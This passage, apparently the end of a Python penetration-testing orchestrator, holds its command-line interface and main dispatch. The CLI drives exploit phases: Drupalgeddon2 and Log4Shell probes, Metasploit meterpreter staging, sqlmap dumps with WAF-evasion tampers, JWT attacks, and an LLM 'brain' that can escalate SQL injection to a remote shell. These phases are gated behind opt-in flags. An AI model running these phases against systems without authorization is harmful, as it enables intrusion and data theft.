        _IDP = ("/login", "/signin", "/sign-in", "/account/login", "/oauth", "/authorize",
                "/connect/authorize", "/sso", "/adfs", "/saml", "/cas/login",
                "login.microsoftonline.com", "accounts.google.com", ".okta.com", ".auth0.com")
        if getattr(r, "history", None) and any(k in chain for k in _IDP):
            return False, "redirected through a login/IdP URL", extra
        _mr = re.search(r'http-equiv=["\']refresh["\'][^>]*url=([^"\'>\s]+)', low)
        if _mr and any(k in _mr.group(1) for k in ("login", "signin", "sso", "authorize")):
            return False, "meta-refresh to a login page", extra
        if "your session has expired" in low or "session expired" in low or "please log in" in low:
            return False, "page indicates the session expired", extra
        # A LOGIN FORM = password input + login context — UNLESS the page also shows
        # AUTHENTICATED markers (logout / sign-out), i.e. an authed page that merely contains a
        # password widget (change-password) — those must NOT be flagged as a login page.
        has_pw = ('type="password"' in low) or ("type='password'" in low)
        login_ctx = any(s in low for s in (
            'name="txtusername"', 'name="username"', 'name="userid"', 'name="loginfmt"',
            'id="loginform"', 'id="login"', "sign in to", ">login<"))
        authed_markers = any(s in low for s in (
            ">logout<", ">log out<", ">sign out<", ">signout<", "/logout", "logoutbutton"))
        if has_pw and login_ctx and not authed_markers:
            return False, "session resolves to a LOGIN page (cookie not authenticated)", extra
        return True, "session authenticated", extra
    except Exception as e:
        # Never block on a network/parse hiccup — proceed, but say we couldn't verify.
        return True, f"pre-flight could not verify ({str(e)[:50]}) — proceeding unverified", ""


def _exit_for_assessment(results) -> None:
    """Exit 2 (distinct from clean 0) when any target's assessment is inconclusive.

    P1 fail-closed: a run where a phase failed / aborted / a core phase degraded must not
    be mistakable for a clean pass by CI or an operator reading only the exit code."""
    try:
        for r in results or []:
            if isinstance(r, dict) and (r.get("assessment_status") == "inconclusive"
                                        or r.get("success") is False):
                log("warn", "ASSESSMENT STATUS: INCONCLUSIVE — exiting 2 (a phase failed/aborted/degraded)")
                sys.exit(2)
    except SystemExit:
        raise
    except Exception:
        pass


def main() -> None:
    parser = argparse.ArgumentParser(
        description="VAPT Orchestrator v4",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
  python3 hunt.py --target example.com              Focused high-yield pipeline (SQLi/RCE/CMS/CVEs)
  python3 hunt.py --target example.com --full       All phases; state-changing exploit probes stay disabled
  python3 hunt.py --target example.com --full --allow-destructive   Permit state-changing PoCs and live exploitation
  python3 hunt.py --target example.com --autonomous Bounded autonomous hunt
  python3 hunt.py --target example.com --resume     Resume the latest recon session
  python3 hunt.py --target example.com --resume 20260322_101530_abcd
  python3 hunt.py --target example.com --quick      Quick focused scan
  python3 hunt.py --target example.com --js-scan    JS analysis + secret extraction
  python3 hunt.py --target example.com --secret-hunt  TruffleHog + GitHound
  python3 hunt.py --target example.com --param-discover  Arjun + ParamSpider
  python3 hunt.py --target example.com --api-fuzz   Kiterunner + Feroxbuster
  python3 hunt.py --target example.com --cors-check  CORS misconfig check
  python3 hunt.py --target example.com --exploit     Drupal/WP nuclei templates + PoC + Metasploit .rc
  python3 hunt.py --target example.com --rce-scan   Log4Shell OOB + CVE-2017-12615 Tomcat PUT + JBoss admin
  python3 hunt.py --target example.com --sqlmap      sqlmap on all SQLi candidates
  python3 hunt.py --target example.com --jwt-audit   jwt_tool: alg=none, crack, RS256→HS256
  python3 hunt.py --target example.com --browser-scan Real-browser validation phase
  python3 hunt.py --target example.com --skip xss,sqli,cors
  python3 hunt.py --semgrep /path/to/source --target example.com
  python3 hunt.py --source-audit /path/to/source --target example.com
  python3 hunt.py --oob-setup                       Show OOB interactsh setup
  python3 hunt.py --triage "IDOR in /api/user/123"  7-question gate
  python3 hunt.py --brain-next --target example.com  Brain: next action?
  python3 hunt.py --status                           Pipeline status
  python3 hunt.py --repair-tools                     Auto-install missing tools, then continue or exit
  python3 hunt.py --setup-wordlists                  Download/refresh all wordlists
        """
    )
    # Core
    parser.add_argument("--target",           type=str,  help="Target: FQDN, IP, or CIDR (e.g. example.com, 192.168.1.1, 10.0.0.0/24)")
    parser.add_argument("--targets-file",     type=str,  metavar="PATH",
                        help="Scan an explicit list of authorized hosts (one per line; URLs/#comments OK), NO subdomain enumeration. Implies --scope-lock. Use for a curated multi-host scope.")
    parser.add_argument("--quick",            action="store_true", help="Quick focused scan mode")
    parser.add_argument("--resume",           nargs="?", const="latest", metavar="SESSION_ID",
                        help="Resume an existing recon session. Omit SESSION_ID to reuse the latest session, or pass a specific session ID to continue that exact recon folder")
    parser.add_argument("--autonomous",       action="store_true",
                        help="Bounded autonomous mode: infer the next best phases from recon evidence and checkpoint progress")
    parser.add_argument("--allow-destructive", action="store_true",
                        help="Authorize state-changing live exploit probes, including remote file "
                             "creation/execution, standalone Drupalgeddon commands and POST PoCs, and "
                             "LIVE msfconsole meterpreter payload staging. Applies to all run modes. Without it, those "
                             "actions stay disabled and review artifacts may still be written.")
    parser.add_argument("--max-steps",        type=int, default=DEFAULT_AUTONOMOUS_STEPS,
                        help=f"Maximum autonomous phases to schedule after recon (default: {DEFAULT_AUTONOMOUS_STEPS})")
    parser.add_argument("--recon-only",       action="store_true")
    parser.add_argument("--scan-only",        action="store_true")
    parser.add_argument("--report-only",      action="store_true")
    parser.add_argument("--prioritize-only",  action="store_true")
    parser.add_argument("--status",           action="store_true")
    parser.add_argument("--repair-tools",     action="store_true",
                        help="Attempt to auto-install missing tools before running")
    parser.add_argument("--allow-system-installs", action="store_true",
                        help="Allow auto-repair to run brew/pip installs in addition to user-space Go/curl/git installs")
    parser.add_argument("--no-auto-install-tools", action="store_true",
                        help="Disable proactive safe tool installation in autonomous mode")
    parser.add_argument("--setup-wordlists",  action="store_true")
    parser.add_argument("--cve-hunt",         action="store_true")
    parser.add_argument("--zero-day",         action="store_true")
    parser.add_argument("--select-targets",   action="store_true")
    parser.add_argument("--top",              type=int, default=10)
    parser.add_argument("--batch-size",       type=int, default=10,
                        help="Subdomains per batch (default: 10)")
    # New phases
    parser.add_argument("--full",             action="store_true",
                        help="Run the full low+high-yield checklist. Default mode focuses on SQLi/RCE/CMS/CVE work")
    parser.add_argument("--js-scan",          action="store_true",
                        help="JS analysis: jsluice + SecretFinder + TruffleHog")
    parser.add_argument("--secret-hunt",      action="store_true",
                        help="Secret scan: TruffleHog on recon + GitHound on GitHub")
    parser.add_argument("--assess-creds",     action="store_true",
                        help="When the secret scan finds a VERIFIED cloud credential, run a "
                             "READ-ONLY blast-radius assessment (identity, IAM/S3 reach, DB "
                             "backups, PII scan). Actively uses the discovered key against the "
                             "cloud account — only enable with authorization for that account.")
    parser.add_argument("--param-discover",   action="store_true",
                        help="Parameter discovery: Arjun + ParamSpider")
    parser.add_argument("--api-fuzz",         action="store_true",
                        help="API brute: Kiterunner + Feroxbuster")
    parser.add_argument("--cors-check",       action="store_true",
                        help="CORS misconfig check on all live hosts")
    parser.add_argument("--exploit",          action="store_true",
                        help="CMS exploit: nuclei Drupal/WP templates + Drupalgeddon2 PoC + Metasploit .rc")
    parser.add_argument("--cms-exploit",      action="store_true",
                        help="Alias for --exploit")
    parser.add_argument("--rce-scan",         action="store_true",
                        help="RCE scan: Log4Shell (CVE-2021-44228) OOB + Tomcat PUT (CVE-2017-12615) + JBoss admin exposure")
    parser.add_argument("--sqlmap",           action="store_true",
                        help="sqlmap on SQLi candidates (level=3, risk=2)")
    parser.add_argument("--jwt-audit",        action="store_true",
                        help="jwt_tool: alg=none, secret crack, RS256→HS256 confusion")
    parser.add_argument("--browser-scan",     action="store_true",
                        help="Real-browser vuln validation: DOM XSS, CSRF, auth bypass, open redirect")
    parser.add_argument("--browser-headed",   action="store_true",
                        help="Show browser window during --browser-scan (default: headless)")
    parser.add_argument("--browser-model",    type=str, default=None, metavar="MODEL",
                        help="Override LLM model for browser agent (default: auto-detect)")
    parser.add_argument("--browser-unsafe",   action="store_true",
                        help="Allow browser tasks that may submit forms or try default credentials")
    parser.add_argument("--scope-lock",       action="store_true",
                        help="Scope-lock: skip subdomain enumeration entirely — test only the exact --target given (no assetfinder/subfinder/amass/crt.sh)")
    parser.add_argument("--max-urls",         type=int, default=0, metavar="N",
                        help="Cap total URLs collected during recon to N (default: 0 = unlimited; priority-ordered: params > JS > API > rest).")
    parser.add_argument("--skip",             action="append", default=[],
                        help="Skip phases/checks. Repeat or comma-separate values, e.g. --skip xss,sqli or --skip api --skip rce")
    parser.add_argument("--semgrep",          type=str, metavar="SOURCE_DIR",
                        help="Run Semgrep static analysis on source directory")
    parser.add_argument("--source-audit",     type=str, metavar="SOURCE_DIR",
                        help="Run deterministic high-impact source audit and write findings")
    parser.add_argument("--oob-setup",        action="store_true",
                        help="Show interactsh OOB setup for blind tests")
    # Brain
    parser.add_argument("--no-brain",         action="store_true")
    parser.add_argument("--brain-only",       action="store_true")
    parser.add_argument("--triage",           type=str, metavar="FINDING")
    parser.add_argument("--brain-next",       action="store_true")
    parser.add_argument("--time",             type=float, default=2.0)
    parser.add_argument("--agent",            action="store_true",
                        help="Use ReAct LLM agent for true autonomous hunting (Ollama tool calling)")
    parser.add_argument("--langgraph",        action="store_true",
                        help="Use real LangGraph backend for agent mode (requires pip install langgraph langchain-ollama)")
    parser.add_argument("--request-file",     type=str, metavar="PATH",
                        help="Raw HTTP request file (Burp export) — runs sqlmap -r directly")
    parser.add_argument("--seed-urls",        type=str, default="", metavar="PATH_OR_LIST",
                        help="Seed specific parameterized URLs (file with one URL/line, or a "
                             "comma-separated list) into the sqli/param test set — for WebForms "
                             "(__doPostBack) / SPA apps whose GET endpoints the crawl can't find")
    parser.add_argument("--post-params",      action="store_true",
                        help="Run POST parameter discovery (katana forms + arjun POST) on target")
    parser.add_argument("--cookie",           type=str, default="",
                        help="Session cookie string for authenticated POST discovery "
                             "(e.g. 'JSESSIONID=abc123; session=xyz')")
    parser.add_argument("--sqlmap-level",     type=int, default=5,
                        help="sqlmap --level for --request-file mode (default 5)")
    parser.add_argument("--sqlmap-risk",      type=int, default=3,
                        help="sqlmap --risk for --request-file mode (default 3)")
    parser.add_argument("--sqlmap-extra",     type=str, default="",
                        help="Extra sqlmap flags (e.g. '--dbms=mysql --technique=BT')")
    parser.add_argument("--sqlmap-tamper",    type=str, default="space2comment,between",
                        help="sqlmap --tamper for --request-file mode; pass '' to disable. "
                             "Tampers help WAF-evasion DETECTION but can corrupt data "
                             "EXTRACTION — a blank --dump auto-retries tamper-less. "
                             "(default: space2comment,between)")
    parser.add_argument("--sqlmap-lean",      action="store_true",
                        help="Request-file mode: SKIP the heavy --dbs --tables enumeration. Use with "
                             "--sqlmap-extra '--sql-query ...'/'--dump ...' for a low-request, "
                             "rate-limit-friendly targeted pull off the cached injection.")
    parser.add_argument("--sqli-rce",         action="store_true",
                        help="Request-file mode: ENABLE the autonomous SQLi→RCE brain escalation "
                             "(issues model-generated os-shell/file-write at the target). "
                             "OFF by default — opt in deliberately.")

    args = parser.parse_args()
    if args.no_brain and args.agent:
        parser.error("--agent requires AI and cannot be combined with --no-brain")
    # Pin the primary target for the post-block retry logic: run_cmd /
    # run_cmd_args finally-blocks poll _wait_for_block_lift() against this host
    # after a watchdog TARGET BLOCKED, so later phases don't run inside the
    # null-route window and report false negatives.
    global _PRIMARY_TARGET
    _PRIMARY_TARGET = (getattr(args, "target", "") or "").strip()
    # Start this invocation clean. Pass only its own preflight gaps through
    # dispatch so per-target resets cannot discard failed authentication or
    # wordlist setup, or accidentally inherit another invocation's failures.
    _reset_degraded()

    # ── Authenticated-session pre-flight (gap fix #2/#3) ──────────────────────
    # Placed BEFORE any mode dispatch (--post-params etc. early-return below) so an
    # authenticated run never silently scans the UNAUTHENTICATED surface. A --cookie that
    # isn't actually logged in (expired/wrong, or lost behind a stickiness-less load
    # balancer) otherwise reports false-negative "0 findings" for the protected app. Verify
    # up-front, pin any LB stickiness cookie, FLAG (not abort) so a heuristic miss never
    # blocks a legitimate scan while the report records the coverage as unreliable.
    _authed = False
    _why = "no authenticated cookie supplied"
    _stick = ""
    if getattr(args, "cookie", "") and getattr(args, "target", ""):
        _auth_scope = None
        if args.scope_lock or args.targets_file:
            _auth_url = args.target if "://" in args.target else f"https://{args.target}"
            _auth_scope = {urlsplit(_auth_url).netloc.lower()}
        _authed, _why, _stick = _verify_authenticated(args.target, args.cookie, exact_hosts=_auth_scope)
        if _stick:
            args.cookie = args.cookie.rstrip("; ") + "; " + _stick
            log("info", "Captured load-balancer stickiness cookie — session pinned to one backend")
        # Hand the verified session (incl. stickiness) to generate_reports so it can run the
        # authenticated authz/IDOR/PII audit without threading the cookie through the pipeline.
        global _AUTHED_COOKIE
        _AUTHED_COOKIE = args.cookie
        if _authed:
            log("ok", f"Auth pre-flight: {_why}")
        else:
            log("warn", f"AUTH PRE-FLIGHT FAILED — {_why}. The --cookie session is NOT "
                        "authenticated; this run would test the UNAUTHENTICATED surface and "
                        "report false-negative '0 findings' for protected pages. Re-capture a "
                        "valid session cookie and re-run.")
            _mark_degraded("auth", f"--cookie session not authenticated ({_why}); authenticated "
                           "coverage is UNRELIABLE — do NOT read '0 findings' as a clean result")
    # --seed-urls: parse once; run_sqlmap_targeted seeds them into the session's candidate set.
    global _SEED_URLS
    _SEED_URLS = _parse_seed_urls(getattr(args, "seed_urls", ""))
    if _SEED_URLS:
        log("info", f"--seed-urls: {len(_SEED_URLS)} URL(s) will be added to the sqli/param test set")

    # SECURITY GATE: the brain's AUTONOMOUS exploit loop (auto_triage_and_exploit, reached via
    # post_scan_hook on every confirmed SQLi) issues model-driven --os-shell/--file-write at the
    # live target. Gate it behind the same --sqli-rce opt-in as the request-file escalation; OFF
    # by default so a normal scan never autonomously attempts RCE/webshell against production.
    if _brain is not None:
        _brain.allow_exploit = bool(getattr(args, "sqli_rce", False))
    resume_requested = args.resume is not None
    resume_session_id = None if args.resume in (None, "", "latest") else args.resume
    skip_items = parse_skip_items(args.skip)

    # Opt-in discovered-credential blast-radius assessment (read-only); see run_secret_hunt.
    global ASSESS_CREDS
    ASSESS_CREDS = bool(getattr(args, "assess_creds", False))

    # ── --targets-file: explicit multi-host scope-lock (no subdomain enum) ────
    targets_file = None
    if getattr(args, "targets_file", None):
        if not os.path.isfile(args.targets_file):
            log("err", f"--targets-file not found: {args.targets_file}")
            sys.exit(1)
        if args.autonomous or getattr(args, "agent", False):
            log("err", "--targets-file is not yet supported with --autonomous/--agent; use --full")
            sys.exit(1)
        _hosts = _read_targets_file(args.targets_file)
        if not _hosts:
            log("err", f"--targets-file {args.targets_file} has no valid hosts")
            sys.exit(1)
        _label = _derive_targets_label(_hosts)
        _hostlist_dir = os.path.join(TARGETS_DIR, "_hostlists")
        os.makedirs(_hostlist_dir, exist_ok=True)
        targets_file = os.path.join(_hostlist_dir, f"{_label}.txt")
        with open(targets_file, "w", encoding="utf-8") as _fh:
            _fh.write("\n".join(_hosts) + "\n")
        if not args.target:
            args.target = _label
        args.scope_lock = True
        log("info", f"Host-list scope: {len(_hosts)} hosts → label '{args.target}' "
                    f"(subdomain enum OFF, scope-locked)")

    # Reject a target carrying shell metacharacters before it ever reaches a
    # shell command string (run_recon / recon dirs). Covers user-supplied AND
    # derived targets. (Codex HIGH)
    if args.target and not _is_safe_target(args.target):
        log("err", f"Unsafe --target {args.target!r}: only FQDN / IP / CIDR characters are allowed")
        sys.exit(1)

    if resume_session_id and not args.target:
        log("err", "--resume SESSION_ID requires --target")
        sys.exit(1)

    brain_requested = not any((
        args.status,
        args.setup_wordlists,
        args.select_targets,
        args.report_only,
        args.oob_setup,
    ))
    if brain_requested and not args.no_brain:
        init_brain(log_errors=True)

    if args.no_brain and _brain:
        _brain.enabled = False
        log("info", "Brain disabled via --no-brain")

    brain_status = (
        f"{MAGENTA}Brain: ON ({_brain.model if _brain else 'unknown'}){NC}"
        if (_brain and _brain.enabled)
        else f"{YELLOW}Brain: OFF{NC}"
    )

    print(f"""
{BOLD}╔══════════════════════════════════════════════════════════╗
║   VAPT Automation Pipeline v4                          ║
║   Recon · JS · Secrets · Params · API · CORS           ║
║   CMS Exploit · SQLmap · JWT · Brain                   ║
╚══════════════════════════════════════════════════════════╝{NC}
  {brain_status}
""")

    if args.status and not args.repair_tools:
        show_status()
        return

    if args.oob_setup:
        run_oob_setup()
        return

    if args.triage:
        if not _brain or not _brain.enabled:
            log("err", "Brain not available")
            sys.exit(1)
        verdict, _ = _brain.triage_finding(args.triage)
        print(f"\n{BOLD}Verdict: {verdict}{NC}")
        return

    if args.brain_next:
        if not _brain or not _brain.enabled:
            log("err", "Brain not available")
            sys.exit(1)
        if not args.target:
            log("err", "--target required")
            sys.exit(1)
        if resume_requested:
            _, recon_dir = _activate_recon_session(
                args.target,
                requested_session_id=resume_session_id or "latest",
                create=False,
            )
            if not recon_dir:
                log("err", f"No recon session found for {args.target} to resume")
                sys.exit(1)
        else:
            _, recon_dir = _activate_recon_session(args.target, create=False)
        findings_dir = _resolve_findings_dir(args.target, session_id=resume_session_id or "latest")
        summary_parts = []
        for d, label in [(recon_dir, "recon"), (findings_dir, "findings")]:
            if os.path.isdir(d):
                files = [f for f in os.listdir(d) if not f.startswith('.')]
                summary_parts.append(f"{label}: {len(files)} items in {d}")
        summary = "\n".join(summary_parts) or f"No data yet for {args.target}"
        _brain.next_action("active hunt", summary, args.time)
        return

    if args.brain_only:
        if not _brain or not _brain.enabled:
            log("err", "Brain not available")
            sys.exit(1)
        if not args.target:
            log("err", "--target required")
            sys.exit(1)
        if resume_requested:
            _, recon_dir = _activate_recon_session(
                args.target,
                requested_session_id=resume_session_id or "latest",
                create=False,
            )
            if not recon_dir:
                log("err", f"No recon session found for {args.target} to resume")
                sys.exit(1)
        else:
            _, recon_dir = _activate_recon_session(args.target, create=False)
        findings_dir = _resolve_findings_dir(args.target, session_id=resume_session_id or "latest")
        _brain.run_full_pipeline(recon_dir, findings_dir)
        return

    if args.semgrep:
        target = args.target or "unknown"
        run_semgrep(args.semgrep, domain=target)
        return

    if args.source_audit:
        target = args.target or "unknown"
        ok = run_source_audit(args.source_audit, domain=target)
        sys.exit(0 if ok else 1)

    # ── --request-file: direct Burp request → sqlmap -r ─────────────────────
    if args.request_file:
        found = run_sqlmap_request_file(
            args.request_file,
            domain=args.target or None,
            level=args.sqlmap_level,
            risk=args.sqlmap_risk,
            extra_flags=args.sqlmap_extra,
            tamper=args.sqlmap_tamper,
            lean=args.sqlmap_lean,
            escalate=args.sqli_rce,
            scope_lock=args.scope_lock,
        )
        sys.exit(0 if found else 1)

    # ── --post-params: discover POST endpoints + params + sqlmap ─────────────
    if args.post_params:
        if not args.target:
            log("err", "--post-params requires --target")
            sys.exit(1)
        run_post_param_discovery(
            args.target,
            cookies=args.cookie,
            scope_lock=args.scope_lock,
        )
        return

    if args.setup_wordlists:
        _bad = setup_wordlists()
        if _bad:
            log("crit", f"Required wordlists unavailable/invalid: {', '.join(_bad)} — "
                        f"exiting non-zero (fail closed; payload coverage would be degraded)")
            sys.exit(1)
        return

    installed, missing = check_tools()
    log("info", f"Binary presence: {len(installed)}/{len(TOOL_REGISTRY)}")
    if missing:
        log("warn", f"Missing: {', '.join(missing)}")

    # v9.24 — readiness layer: tools may be present on PATH yet broken (no
    # config/key/wordlist). Surface those so a "34/34 installed" banner doesn't
    # imply full capability when e.g. git-hound has no config.yml.
    for _gap in check_tool_readiness(installed):
        log("warn", f"Not ready: {_gap['tool']} — {_gap['reason']}")

    should_auto_repair = bool(missing) and (
        args.repair_tools or (args.autonomous and not args.no_auto_install_tools)
    )
    if should_auto_repair:
        mode = "full" if args.allow_system_installs else "safe"
        log("info", f"Autonomous dependency repair: attempting {mode} recovery for {len(missing)} missing tools")
        repair = auto_repair_tools(missing, include_system=args.allow_system_installs)
        if repair["installed"]:
            log("ok", f"Installed: {', '.join(repair['installed'])}")
        if repair["failed"]:
            log("warn", f"Failed: {', '.join(repair['failed'])}")
        if repair["skipped"]:
            skipped_mode = ("manual install required" if args.allow_system_installs
                            else "needs --allow-system-installs or manual install")
            log("warn", f"Skipped: {', '.join(repair['skipped'])} ({skipped_mode})")

        installed, missing = check_tools()
        log("info", f"Binary presence after repair: {len(installed)}/{len(TOOL_REGISTRY)}")
        if missing:
            log("warn", f"Still missing: {', '.join(missing)}")

    if args.status:
        show_status()
        return

    if args.repair_tools and not any((
        args.target,
        args.select_targets,
        args.report_only,
        args.semgrep,
        args.source_audit,
        args.triage,
        args.brain_next,
        args.brain_only,
        args.oob_setup,
    )):
        return

    if args.select_targets:
        select_targets(top_n=args.top)
        return

    if args.report_only:
        if args.target:
            generate_reports(args.target)
        elif os.path.isdir(FINDINGS_DIR):
            for d in os.listdir(FINDINGS_DIR):
                if os.path.isdir(_findings_domain_root(d)):
                    generate_reports(d)
        return

    if not os.path.exists(os.path.join(WORDLIST_DIR, "common.txt")):
        _bad = setup_wordlists()
        if _bad:
            # Auto-setup path: a broken required payload list degrades coverage silently —
            # surface it (a coverage gap; check_tool_readiness also flags it) but don't hard
            # abort the whole engagement, since recon/scan phases still run usefully.
            _mark_degraded("wordlists",
                           f"required payload wordlists missing/invalid: {', '.join(_bad)} — run --setup-wordlists")

    preflight_coverage = [dict(gap) for gap in _DEGRADED_CAPABILITIES]
    if args.target:
        resume_label = resume_session_id or ("latest" if resume_requested else "new")
        log("info", f"Target: {args.target} | batch={args.batch_size} | full={args.full} | autonomous={args.autonomous} | agent={getattr(args, 'agent', False)} | session={resume_label}")
        if getattr(args, "agent", False):
            try:
                from agent import run_agent_hunt
            except ImportError as _ae:
                log("err", f"agent.py not found or missing dependency: {_ae}")
                log("err", "Ensure agent.py is in the same directory. pip install ollama")
                sys.exit(1)
            result = run_agent_hunt(
                args.target,
                scope_lock=args.scope_lock,
                max_urls=args.max_urls,
                max_steps=args.max_steps,
                time_budget_hours=args.time,
                cookies=getattr(args, "cookie", ""),
                model=None,
                resume_session_id=resume_session_id,
                use_langgraph=getattr(args, "langgraph", False),
            )
            print_dashboard([result])
            _exit_for_assessment([result])
            return
        elif args.autonomous:
            result = run_autonomous_hunt(
                args.target,
                quick=args.quick,
                full=args.full,
                resume=resume_requested,
                resume_session_id=resume_session_id,
                batch_size=args.batch_size,
                max_steps=args.max_steps,
                allow_destructive=args.allow_destructive,
                initial_coverage=preflight_coverage,
                skip_items=skip_items,
                time_left_hours=args.time,
                scope_lock=args.scope_lock,
                max_urls=args.max_urls,
            )
        else:
            result = hunt_target(
                args.target,
                quick=args.quick,
                resume=resume_requested,
                resume_session_id=resume_session_id,
                recon_only=args.recon_only,
                scan_only=args.scan_only,
                cve_hunt=args.cve_hunt,
                zero_day=args.zero_day,
                prioritize_only=args.prioritize_only,
                batch_size=args.batch_size,
                js_scan=args.js_scan,
                param_discover=args.param_discover,
                api_fuzz=args.api_fuzz,
                secret_hunt=args.secret_hunt,
                cors_check=args.cors_check,
                cms_exploit=args.exploit or args.cms_exploit,
                rce_scan=args.rce_scan,
                sqlmap_scan=args.sqlmap,
                jwt_audit=args.jwt_audit,
                post_param_discover=args.post_params,
                cookie=args.cookie,
                skip_items=skip_items,
                full=args.full,
                scope_lock=args.scope_lock,
                max_urls=args.max_urls,
                targets_file=targets_file,
                browser_scan=args.browser_scan,
                browser_headed=args.browser_headed,
                browser_model=args.browser_model,
                browser_unsafe=args.browser_unsafe,
                allow_destructive=args.allow_destructive,
                initial_coverage=preflight_coverage,
                enable_ai=not args.no_brain,
            )
        print_dashboard([result])
        _exit_for_assessment([result])
        return

    # Full pipeline
    if args.autonomous:
        log("err", "--autonomous currently requires --target")
        sys.exit(1)

    log("info", "Starting full pipeline...")
    targets = select_targets(top_n=args.top)
    if not targets:
        log("err", "No targets. Exiting.")
        sys.exit(1)

    results = []
    for i, target in enumerate(targets):
        domains = target.get("scope_domains", [])
        if not domains:
            continue
        primary = domains[0]
        log("info", f"[{i+1}/{len(targets)}] {target.get('name', primary)} → {primary}")
        result = hunt_target(
            primary,
            quick=args.quick,
            resume=resume_requested,
            resume_session_id=resume_session_id,
            batch_size=args.batch_size,
            full=args.full,
            browser_scan=args.browser_scan if hasattr(args, "browser_scan") else False,
            browser_headed=args.browser_headed if hasattr(args, "browser_headed") else False,
            browser_model=args.browser_model if hasattr(args, "browser_model") else None,
            browser_unsafe=args.browser_unsafe if hasattr(args, "browser_unsafe") else False,
            allow_destructive=args.allow_destructive if hasattr(args, "allow_destructive") else False,
            initial_coverage=preflight_coverage,
            enable_ai=not args.no_brain,
        )
        results.append(result)

    print_dashboard(results)
    _exit_for_assessment(results)


def _flush_abort_coverage() -> None:
    """Persist the (aborted) coverage accumulator to disk so an interrupted run leaves
    an honest record instead of no coverage.json / a stale completion marker."""
    try:
        if _LAST_FINDINGS_DIR:
            write_coverage_json(_LAST_FINDINGS_DIR)
    except Exception:
        pass


def _sigterm_abort_handler(signum, frame):
    log("warn", "SIGTERM received — terminating active scanner groups and aborting run")
    _terminate_all_active_groups()
    _flush_abort_coverage()
    raise SystemExit(143)


if __name__ == "__main__":
    import atexit as _atexit
    _atexit.register(_terminate_all_active_groups)   # final backstop: never leave a live group
    try:
        signal.signal(signal.SIGTERM, _sigterm_abort_handler)
    except Exception:
        pass
    try:
        main()
    except KeyboardInterrupt:
        # Any SIGINT that escaped a launcher's own teardown ends here — kill every
        # remaining group, flush the aborted coverage, and exit 130 (never 0).
        log("warn", "Aborted by user (SIGINT) — terminating active scanner groups")
        _terminate_all_active_groups()
        _flush_abort_coverage()
        sys.exit(130)
